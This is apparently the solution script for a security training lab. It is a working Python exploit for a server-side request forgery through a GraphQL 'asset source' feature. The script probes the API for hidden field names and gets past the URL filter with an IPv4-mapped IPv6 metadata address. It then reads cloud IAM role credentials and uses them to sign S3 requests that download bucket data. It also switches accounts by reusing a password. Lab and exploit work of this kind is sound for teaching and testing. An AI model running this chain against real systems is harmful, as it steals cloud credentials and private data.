#!/usr/bin/env python3
"""GQL-INS-01 solution: a beta asset source at [::ffff:169.254.169.254] reads the previews role's credentials.

    python3 solution.py --app http://127.0.0.1:9080 --academy http://127.0.0.1:9090 --user maya.chen --password ...

The beta API is Bluefin's: when --user has no beta access the script signs in as priya.nair (Bluefin's owner) with
the same password. Exit 0 once the dashboard shows the lab solved; 2 when the range refuses a step (the patched
build). Standard library only.
"""
from __future__ import annotations

import argparse
import datetime as dt
import hashlib
import hmac
import html
import http.cookiejar
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from xml.etree import ElementTree

LAB = "gql-ins-01-asset-source"
BUCKET = "nexalink-finance"
METADATA = "http://[::ffff:169.254.169.254]/latest/meta-data/iam/security-credentials/"


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Site:
    def __init__(self, base: str):
        self.base = base.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect(),
                                                  urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def request(self, method: str, path: str, form: dict | None = None, body=None,
                headers: dict | None = None) -> tuple[int, str]:
        hdrs = dict(headers or {})
        data = None
        if form is not None:
            data = urllib.parse.urlencode(form).encode()
            hdrs["Content-Type"] = "application/x-www-form-urlencoded"
        elif body is not None:
            data = json.dumps(body).encode()
            hdrs["Content-Type"] = "application/json"
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=hdrs)
        try:
            with self.opener.open(req, timeout=60) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            return exc.code, exc.read().decode("utf-8", "replace")

    def csrf(self, path: str) -> str:
        _status, page = self.request("GET", path)
        m = re.search(r'name="csrf_token" value="([^"]+)"', page) or \
            re.search(r'<meta name="csrf-token" content="([^"]+)"', page)
        if not m:
            raise SystemExit(f"no CSRF token on {path}")
        return html.unescape(m.group(1))


def sign_in(app: Site, user: str, password: str) -> None:
    status, _ = app.request("POST", "/login", form={"username": user, "password": password,
                                                     "csrf_token": app.csrf("/login")})
    if status not in (302, 303):
        raise SystemExit(f"sign-in as {user} failed (HTTP {status})")


def api_key(app: Site) -> str:
    for _ in range(2):
        token = app.csrf("/settings/api-keys")
        _status, page = app.request("POST", "/settings/api-keys", form={"name": "brand assets", "csrf_token": token})
        m = re.search(r'id="new-key">([^<]+)<', page)
        if m:
            return html.unescape(m.group(1)).strip()
        for key_id in re.findall(r'action="/settings/api-keys/(\d+)/revoke"', page):     # at the 10-key limit
            app.request("POST", f"/settings/api-keys/{key_id}/revoke", form={"csrf_token": token})
    raise SystemExit("no API key was shown")


def wait_solved(academy: Site, timeout: float = 20) -> bool:
    deadline = time.time() + timeout
    while time.time() < deadline:
        status, text = academy.request("GET", f"/labs/{LAB}/status")
        if status == 200 and json.loads(text).get("solved"):
            return True
        time.sleep(0.5)
    return False


# -- AWS Signature Version 4 ------------------------------------------------------------------------------------------
def _hmac(key: bytes, msg: str) -> bytes:
    return hmac.new(key, msg.encode(), hashlib.sha256).digest()


def s3_get(base: str, path: str, query: str, creds: dict) -> tuple[int, str]:
    url = base.rstrip("/") + path + (f"?{query}" if query else "")
    parts = urllib.parse.urlsplit(url)
    now = dt.datetime.now(dt.timezone.utc)
    amz_date, day = now.strftime("%Y%m%dT%H%M%SZ"), now.strftime("%Y%m%d")
    payload = hashlib.sha256(b"").hexdigest()
    headers = {"host": parts.netloc, "x-amz-content-sha256": payload, "x-amz-date": amz_date,
               "x-amz-security-token": creds["Token"]}
    canonical_query = "&".join(f"{urllib.parse.quote(k, safe='-_.~')}={urllib.parse.quote(v, safe='-_.~')}"
                               for k, v in sorted(urllib.parse.parse_qsl(parts.query, keep_blank_values=True)))
    signed = ";".join(sorted(headers))
    canonical = "\n".join(["GET", parts.path, canonical_query, "".join(f"{k}:{headers[k]}\n" for k in sorted(headers)),
                           signed, payload])
    scope = f"{day}/eu-west-2/s3/aws4_request"
    to_sign = "\n".join(["AWS4-HMAC-SHA256", amz_date, scope, hashlib.sha256(canonical.encode()).hexdigest()])
    key = _hmac(_hmac(_hmac(_hmac(("AWS4" + creds["SecretAccessKey"]).encode(), day), "eu-west-2"), "s3"),
                "aws4_request")
    sig = hmac.new(key, to_sign.encode(), hashlib.sha256).hexdigest()
    out = {k: v for k, v in headers.items() if k != "host"}
    out["Authorization"] = (f"AWS4-HMAC-SHA256 Credential={creds['AccessKeyId']}/{scope}, SignedHeaders={signed}, "
                            f"Signature={sig}")
    req = urllib.request.Request(url, headers=out)
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    try:
        with opener.open(req, timeout=30) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--app", default="http://127.0.0.1:9080")
    ap.add_argument("--academy", default="http://127.0.0.1:9090")
    ap.add_argument("--user", default="priya.nair")
    ap.add_argument("--password", required=True)
    args = ap.parse_args()
    academy = Site(args.academy)

    def session(user: str):
        app = Site(args.app)
        sign_in(app, user, args.password)
        auth = {"Authorization": f"Bearer {api_key(app)}", "Accept": "application/json"}

        def beta(query: str, variables: dict | None = None) -> tuple[int, dict]:
            status, text = app.request("POST", "/graphql/beta", body={"query": query, "variables": variables or {}},
                                       headers=auth)
            try:
                return status, json.loads(text)
            except ValueError:
                return status, {}
        return beta

    beta = session(args.user)
    status, _out = beta("{ viewer { username } }")
    if status == 403:
        print(f"1. {args.user}'s workspace has no beta API; signing in as priya.nair (Bluefin Analytics)")
        beta = session("priya.nair")
    else:
        print("1. Signed in as", args.user)

    def messages(out: dict) -> list[str]:
        return [e.get("message", "") for e in out.get("errors") or []]

    print("2. Introspection is off; the validation errors still suggest names:")
    for probe in ("{ __schema { types { name } } }", "{ assetSourcs { id } }", "mutation { registerAssetSourc }",
                  "mutation { registerAssetSource(input: {}) { id } }", "{ assetSource(id: 1) { fetc } }",
                  "{ assetSource(id: 1) { fetch { bod } } }"):
        print(f"   {probe:52} -> {messages(beta(probe)[1])[:1]}")

    register = "mutation R($u: String!) { registerAssetSource(input: {url: $u, name: \"Brand kit\"}) { id url } }"
    fetch = "query F($id: ID!) { assetSource(id: $id) { fetch { status contentType body } } }"

    def pull(url: str) -> str | None:
        out = beta(register, {"u": url})[1]
        source = (out.get("data") or {}).get("registerAssetSource")
        if not source:
            print(f"   register {url} -> {messages(out)}")
            return None
        out = beta(fetch, {"id": source["id"]})[1]
        got = ((out.get("data") or {}).get("assetSource") or {}).get("fetch")
        if not got:
            print(f"   fetch {url} -> {messages(out)}")
            return None
        if got.get("status") != 200:
            print(f"   fetch {url} -> HTTP {got.get('status')} {(got.get('body') or '')[:120]!r}")
        return got.get("body") or ""

    print("3. The check refuses IPv4 literals and names that point inside:")
    for url in ("http://169.254.169.254/latest/meta-data/", "http://172-31-93-20.ip.oast.test/"):
        print(f"   {url:52} -> {messages(beta(register, {'u': url})[1])}")

    print("4. A bracketed IPv4-mapped IPv6 host is neither, so it is accepted:")
    role = pull(METADATA)
    if role is None:
        return 2
    role = role.strip().split()[0]
    print("   role:", role)
    body = pull(METADATA + role)
    if body is None:
        return 2
    m = re.search(r'\{[^{}]*"AccessKeyId"[^{}]*\}', body)
    if not m:
        print("   no credentials in", body[:200])
        return 2
    creds = json.loads(m.group(0))
    print("   credentials for", creds["AccessKeyId"])

    status, listing = s3_get(args.app, f"/storage/{BUCKET}", "list-type=2", creds)
    if status != 200:
        print("5. listing refused:", status, listing[:200])
        return 2
    items = []
    for el in ElementTree.fromstring(listing).iter():
        if el.tag.rsplit("}", 1)[-1] == "Contents":
            vals = {c.tag.rsplit("}", 1)[-1]: (c.text or "") for c in el}
            items.append((vals.get("LastModified", ""), vals.get("Key", "")))
    newest = max(items)[1]
    status, data = s3_get(args.app, f"/storage/{BUCKET}/{urllib.parse.quote(newest)}", "", creds)
    print(f"5. GET {BUCKET}/{newest} -> {status}, {len(data)} bytes")
    if status == 200 and wait_solved(academy):
        print("6. The dashboard shows the lab solved")
        return 0
    print("6. The dashboard did not record a solve")
    return 1


if __name__ == "__main__":
    sys.exit(main())
